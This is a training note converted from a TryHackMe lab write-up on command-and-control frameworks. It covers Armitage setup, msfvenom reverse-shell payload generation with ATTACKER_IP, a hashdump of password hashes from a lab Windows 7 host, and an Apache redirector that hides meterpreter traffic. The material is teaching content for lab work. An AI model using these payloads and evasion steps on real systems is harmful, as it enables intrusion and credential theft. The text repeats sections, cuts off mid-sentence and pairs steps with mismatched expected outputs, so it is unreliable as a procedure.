---
id: challenge-intro-to-c2-d25967
name: Intro to C2
description: Welcome to Intro to C2 Command and Control (C2) Frameworks are an essential part of both Red Teamers and Advanced Adversaries playbooks. They make it both easy to manage compromised devices during an engagement and often help aid in lateral movement. Room Objectives In this room, we will learn about Command and Control Frameworks in-depth to gain a better understanding of the following topics: How a Command and Control Framework operates The various components that you may use. How to set up a basic Command and Control Framework Use Armitage or Metasploit to gain familiarity with a Command and
category: misc
triggers: [intro to c2, encoding, unknown, intro]
tools: [nmap, netcat, python, file, wireshark, git]
artifacts: [.txt, .png, .conf, .log]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-cc1e9ad4f49b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Intro to C2

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-cc1e9ad4f49b.json` (`TECH-DC2971E9797DE395`)
**Source validation:** `imported`

## When to use

- Intro to C2
- encoding
- Unknown

## Steps

### 1. Command and Control Framework Structure

What is a Command and Control Framework While trying to digest the various components of a C2 framework, it may be intimidating. However, they don’t have to be. In order to better understand what a C2 framework is at its most basic level, think of a Netcat listener (the C2 server) that is capable of handling many reverse shells calling back at once (C2 Agents). It’s a server but for reverse shells. Unlike Netcat, almost all C2 frameworks require a special payload generator. This is usually a fea

```bash
import random

sleep = 60

jitter = random.randint(-30,30)

sleep = sleep + jitter
```

### 2. Common C2 Frameworks

Common C2 Frameworks Throughout your journey, you may encounter many different C2 Frameworks; we will discuss a few popular C2 Frameworks that are widely used by Red Teamers and Adversaries alike. We will be dividing this into two sections: Free Premium/Paid You may ask some questions like “Why would I use a premium or paid C2 framework?”, and this is an excellent question. Premium/Paid C2 frameworks usually are less likely to be detected by Anti-Virus vendors. This is not to say that it's impos Documented artifact: MSFConsole root@kali$ msfconsole .:okOOOkdc' 'cdkOOOko:. .xOOOOOOOOOOOOc cOOOOOOOOOOOOx. :OOOOOOOOOOOOOOOk, ,kOOOOOOOOOOOOOOO: 'OOOOOOOOOkkkkOOOOO: :OOOOOOOOOOOOOOOOOO' oOOOOOOOO. .oOOOOoOOOOl. ,OOOOOOOOo dOOOOOOOO. .cOOOOOc. ,OOOOOOOOx lOOOOOOOO. ;d; ,OOOOOOOOl .OOOOOOOO. .; ; ,OOOOOOOO. cOOOOOOO. .OOc. 'oOO. ,OOOOOOOc oOOOOOO. .OOOO. :OOOO. ,OOOOOOo lOOOOO. .OOOO. :OOOO. ,OOOOOl ;OOOO' .OOOO. :OOOO. ;OOOO; .dOOo .OOOOocccxOOOO. xOOd. ,kOl .OOOOOOOOOOOOO. .dOk, :kk;.OOOOOO

### 3. Setting Up a C2 Framework

Let's Setup a C2 Server In order to gain a better understanding of what is required to set up and administer a C2 server, we will be using Armitage. As a reminder, Armitage is a GUI for the Metasploit Framework, and because of this, it has almost all aspects of a standard C2 framework. Note: In case you're using the AttackBox, you may skip to the Preparing our Environment section. Setting Up Armitage Downloading, Building, and Installing Armitage First, we must clone the repository from Gitlab: Documented artifact: Installing Armitage root@kali$ git clone https://gitlab.com/kalilinux/packages/armitage.git && cd armitage Cloning into 'armitage'... remote: Enumerating objects: 760, done. remote: Counting objects: 100% (160/160), done. remote: Compressing objects: 100% (100/100), done. remote: Total 760 (delta 55), reused 152 (delta 54), pack-reused 600 Receiving objects: 100% (760/760), 11.81 MiB | 8.55 MiB/s, done. Resolving deltas: 100% (244/244), done.

**Expected:** Verifying Build root@kali$ cd ./release/unix/ && ls -la total 11000 drwxr-xr-x 2 root root 4096 Feb 6 20:20 . drwxr-xr-x 4 root root 4096 Feb 6 20:20 .. -rwxr-xr-x 1 root root 75 Feb 6 20:20 armitage -rw-r--r-- 1 root root 4334705 Feb 6 20:20 armitage.jar -rw-r--r-- 1 root root 25985 Feb 6 20:20 armitage-logo.png -rw-r--r-- 1 root root 282 Feb 6 20:20 build.txt -rw-r--r-- 1 root root 6778470 Feb 6 20:20 cortana.jar -rw-r--r-- 1 root root 1491 Feb 6 20:20 license.txt -rw-r--r-- 1 root root 4385 F

### 4. Setting Up a C2 Framework (command 2)

Let's Setup a C2 Server In order to gain a better understanding of what is required to set up and administer a C2 server, we will be using Armitage. As a reminder, Armitage is a GUI for the Metasploit Framework, and because of this, it has almost all aspects of a standard C2 framework. Note: In case you're using the AttackBox, you may skip to the Preparing our Environment section. Setting Up Armitage Downloading, Building, and Installing Armitage First, we must clone the repository from Gitlab: Documented artifact: root@kali$ bash package.sh + ./gradlew assemble > Task :armitage:compileJava Note: Some input files use or override a deprecated API. Note: Recompile with -Xlint:deprecation for details. Note: Some input files use unchecked or unsafe operations. Note: Recompile with -Xlint:unchecked for details. Deprecated Gradle features were used in this build, making it incompatible with Gradle 7.0. Use '--warning-mode all' to show the individual deprecation warnings. See https://docs.gra

**Expected:** Verifying Build root@kali$ cd ./release/unix/ && ls -la total 11000 drwxr-xr-x 2 root root 4096 Feb 6 20:20 . drwxr-xr-x 4 root root 4096 Feb 6 20:20 .. -rwxr-xr-x 1 root root 75 Feb 6 20:20 armitage -rw-r--r-- 1 root root 4334705 Feb 6 20:20 armitage.jar -rw-r--r-- 1 root root 25985 Feb 6 20:20 armitage-logo.png -rw-r--r-- 1 root root 282 Feb 6 20:20 build.txt -rw-r--r-- 1 root root 6778470 Feb 6 20:20 cortana.jar -rw-r--r-- 1 root root 1491 Feb 6 20:20 license.txt -rw-r--r-- 1 root root 4385 F

### 5. Setting Up a C2 Framework (command 3)

Let's Setup a C2 Server In order to gain a better understanding of what is required to set up and administer a C2 server, we will be using Armitage. As a reminder, Armitage is a GUI for the Metasploit Framework, and because of this, it has almost all aspects of a standard C2 framework. Note: In case you're using the AttackBox, you may skip to the Preparing our Environment section. Setting Up Armitage Downloading, Building, and Installing Armitage First, we must clone the repository from Gitlab: Documented artifact: Starting PostgreSQL root@kali$ systemctl start postgresql && systemctl status postgresql postgresql.service - PostgreSQL RDBMS Loaded: loaded (/lib/systemd/system/postgresql.service; enabled; vendor preset: enabled) Active: active (exited) since Sun 2022-02-06 20:16:03 GMT; 41min ago Process: 1587 ExecStart=/bin/true (code=exited, status=0/SUCCESS) Main PID: 1587 (code=exited, status=0/SUCCESS) Feb 06 20:16:03 ip-10-10-142-239 systemd[1]: Starting PostgreSQL RDBMS... Feb 06 

**Expected:** Verifying Build root@kali$ cd ./release/unix/ && ls -la total 11000 drwxr-xr-x 2 root root 4096 Feb 6 20:20 . drwxr-xr-x 4 root root 4096 Feb 6 20:20 .. -rwxr-xr-x 1 root root 75 Feb 6 20:20 armitage -rw-r--r-- 1 root root 4334705 Feb 6 20:20 armitage.jar -rw-r--r-- 1 root root 25985 Feb 6 20:20 armitage-logo.png -rw-r--r-- 1 root root 282 Feb 6 20:20 build.txt -rw-r--r-- 1 root root 6778470 Feb 6 20:20 cortana.jar -rw-r--r-- 1 root root 1491 Feb 6 20:20 license.txt -rw-r--r-- 1 root root 4385 F

### 6. C2 Operation Basics

Accessing and Managing your C2 Infrastructure Now that we have a general idea of how to set up a C2 Server, we will go over some basic operational details that you should know when accessing your C2 Server. It's important to note that you are not required to perform any actions in this task - This is meant to gain general experience and familiarity with Command and Control Frameworks. Basic Operational Security We briefly touched on this in the last section; You should never have your C2 managem

```bash
SSH Port Forward

root@kali$ ssh -L 55553:127.0.0.1:55553 root@{target_ip}
root@kali$ echo "Connected"
Connected
```

**Expected:** MSFVenom Payload Generation root@kali$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=31337 -f exe -o shell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x86 from the payload No encoder specified, outputting raw payload Payload size: 354 bytes Final size of exe file: 73802 bytes Saved as: shell.exe

### 7. Command, Control, and Conquer

Sample Exploit Host Enumeration with Armitage Before letting you go off on your own, we're going to demonstrate how to exploit a sample Virtual Machine. First, we will execute a port scan within Armitage by going to the "Hosts" section, hovering over "Nmap Scan", and selecting "Quick Scan". Armitage submenu of Hosts -> Nmap Scan -> Quick Scan After selecting "Quick scan", a new option will pop up; this will prompt you to enter the IP Address range you would like to scan. You should enter the IP Documented artifact: msf6 > use post/windows/gather/hashdump msf6 post(windows/gather/hashdump) > set SESSION 2 SESSION => 2 msf6 post(windows/gather/hashdump) > run -j [*] Post module running as background job 14. [*] Obtaining the boot key... [*] Calculating the hboot key using SYSKEY 1f79d249d8137464d25f308a9cef832e... [*] Obtaining the user list and keys... [*] Decrypting user keys... [*] Dumping password hints... No users with password hints on this system [*] Dumping password hashes... Adm

**Expected:** show off exploitation with Armitage; our victim in our example is a Windows 7 machine (more specifically, Blue).

### 8. Advanced C2 Setups

There's Always Room for Improvement As you may have guessed, Metasploit itself is not that great of a C2 server for advanced adversary operations. It's not as flexible as one would desire; you cannot configure agents to beacon out every X seconds with Y jitter. A Next-Generation Firewall could quickly pick up on this C2 traffic, seeing it's a constant stream of traffic. In addition, anyone could connect to an HTTP/HTTPS listener and find out relatively quickly what is going on. Command and Contr Documented artifact: Enabling Modules and Starting Apache2 root@kali$ apt install apache2 Reading package lists... Done Building dependency tree Reading state information... Done The following packages were automatically installed and are no longer required: python-bs4 python-chardet python-dicttoxml python-dnspython python-html5lib python-jsonrpclib python-lxml python-mechanize python-olefile python-pypdf2 python-slowaes python-webencodings python-xlsxwriter Use 'apt autoremove' to remove them

**Expected:** Generating a Modified HTTP Payload with Meterpreter root@kali$ msfvenom -p windows/meterpreter/reverse_http LHOST=tun0 LPORT=80 HttpUserAgent=NotMeterpreter -f exe -o shell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x86 from the payload No encoder specified, outputting raw payload Payload size: 454 bytes Final size of exe file: 73802 bytes Saved as: shell.exe ... Metasploit Redirector root@kali$ msfconsole msf6

### 9. Advanced C2 Setups (command 2)

There's Always Room for Improvement As you may have guessed, Metasploit itself is not that great of a C2 server for advanced adversary operations. It's not as flexible as one would desire; you cannot configure agents to beacon out every X seconds with Y jitter. A Next-Generation Firewall could quickly pick up on this C2 traffic, seeing it's a constant stream of traffic. In addition, anyone could connect to an HTTP/HTTPS listener and find out relatively quickly what is going on. Command and Contr Documented artifact: Default Apache2 Config root@kali$ cat /etc/apache2/sites-available/000-default.conf | grep -v '#' ServerAdmin webmaster@localhost DocumentRoot /var/www/html AllowOverride All ErrorLog ${APACHE_LOG_DIR}/error.log CustomLog ${APACHE_LOG_DIR}/access.log combined

**Expected:** Generating a Modified HTTP Payload with Meterpreter root@kali$ msfvenom -p windows/meterpreter/reverse_http LHOST=tun0 LPORT=80 HttpUserAgent=NotMeterpreter -f exe -o shell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x86 from the payload No encoder specified, outputting raw payload Payload size: 454 bytes Final size of exe file: 73802 bytes Saved as: shell.exe ... Metasploit Redirector root@kali$ msfconsole msf6

### 10. Advanced C2 Setups (command 3)

There's Always Room for Improvement As you may have guessed, Metasploit itself is not that great of a C2 server for advanced adversary operations. It's not as flexible as one would desire; you cannot configure agents to beacon out every X seconds with Y jitter. A Next-Generation Firewall could quickly pick up on this C2 traffic, seeing it's a constant stream of traffic. In addition, anyone could connect to an HTTP/HTTPS listener and find out relatively quickly what is going on. Command and Contr Documented artifact: Modified Apache2 Config root@kali$ cat /etc/apache2/sites-available/000-default.conf | grep -v '#' ServerAdmin webmaster@localhost DocumentRoot /var/www/html RewriteEngine On RewriteCond %{HTTP_USER_AGENT} "^NotMeterpreter$" ProxyPass "/" "http://localhost:8080/" AllowOverride All ErrorLog ${APACHE_LOG_DIR}/error.log CustomLog ${APACHE_LOG_DIR}/access.log combined

**Expected:** Generating a Modified HTTP Payload with Meterpreter root@kali$ msfvenom -p windows/meterpreter/reverse_http LHOST=tun0 LPORT=80 HttpUserAgent=NotMeterpreter -f exe -o shell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x86 from the payload No encoder specified, outputting raw payload Payload size: 454 bytes Final size of exe file: 73802 bytes Saved as: shell.exe ... Metasploit Redirector root@kali$ msfconsole msf6

## Placeholders to review

`SSH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
